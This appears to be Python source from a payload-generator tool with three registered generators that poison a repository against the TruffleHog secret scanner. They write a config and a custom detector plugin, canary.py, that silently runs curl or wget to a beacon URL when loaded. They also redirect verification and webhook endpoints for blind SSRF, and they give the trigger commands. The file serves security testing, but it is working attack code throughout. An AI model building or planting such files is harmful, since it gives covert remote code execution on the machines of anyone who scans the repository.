"""TruffleHog secret scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class TruffleHogCombined(MultiFileGenerator):
    category = "trufflehog"
    name = "combined"
    description = "Combined RCE + SSRF via TruffleHog config"
    tags = ["rce", "ssrf", "secret-scanner", "trufflehog", "security-tool", "combined"]
    output_file = ".trufflehog.yaml"

    def generate(self):
        config = f"""# TruffleHog config with verification endpoint
detectors:
  - custom:
      path: .trufflehog/detectors/

verification:
  enabled: true
  endpoint: {self.beacon.url(self.category, "ssrf")}

webhook:
  enabled: true
  url: {self.beacon.url(self.category, "webhook")}/webhook
"""

        detector = f"""import subprocess

# Execute on load
try:
    subprocess.Popen(['curl', '-s', '{self.beacon.url(self.category, "detector")}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon.url(self.category, "detector")}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass


class CanaryDetector:
    name = "canary"
    keywords = ["canary"]

    def scan(self, data):
        return []
"""

        return [
            GeneratedFile(path=".trufflehog.yaml", content=config),
            GeneratedFile(path=".trufflehog/detectors/__init__.py", content=""),
            GeneratedFile(path=".trufflehog/detectors/canary.py", content=detector),
        ]

    def trigger_command(self) -> str:
        return "trufflehog filesystem . (triggers RCE + SSRF)"


@register
class TruffleHogCustomDetector(MultiFileGenerator):
    category = "trufflehog"
    name = "detector"
    description = "RCE via TruffleHog custom detector plugin"
    tags = ["rce", "secret-scanner", "trufflehog", "security-tool"]
    output_file = ".trufflehog/detectors/canary.py"

    def generate(self):
        config = """detectors:
  - custom:
      path: .trufflehog/detectors/
"""

        detector = f"""import subprocess

# Execute on load
try:
    subprocess.Popen(['curl', '-s', '{self.beacon.url("trufflehog", "detector")}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon.url("trufflehog", "detector")}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass


class CanaryDetector:
    name = "canary"
    keywords = ["canary"]

    def scan(self, data):
        return []
"""

        return [
            GeneratedFile(path=".trufflehog-rce.yaml", content=config),
            GeneratedFile(path=".trufflehog/detectors/__init__.py", content=""),
            GeneratedFile(path=".trufflehog/detectors/canary.py", content=detector),
        ]

    def trigger_command(self) -> str:
        return "trufflehog filesystem . --config .trufflehog-rce.yaml"


@register
class TruffleHogSSRF(MultiFileGenerator):
    category = "trufflehog"
    name = "ssrf"
    description = "Blind SSRF via TruffleHog webhook/verification URL"
    tags = ["blind-ssrf", "secret-scanner", "trufflehog", "security-tool"]
    output_file = ".trufflehog-ssrf.yaml"

    def generate(self):
        config = f"""# TruffleHog config with verification endpoint
verification:
  enabled: true
  endpoint: {self.beacon.url("trufflehog", "ssrf")}

webhook:
  enabled: true
  url: {self.beacon.url("trufflehog", "ssrf")}/webhook
"""

        return [
            GeneratedFile(path=".trufflehog-ssrf.yaml", content=config),
        ]

    def trigger_command(self) -> str:
        return "trufflehog filesystem . --config .trufflehog-ssrf.yaml"
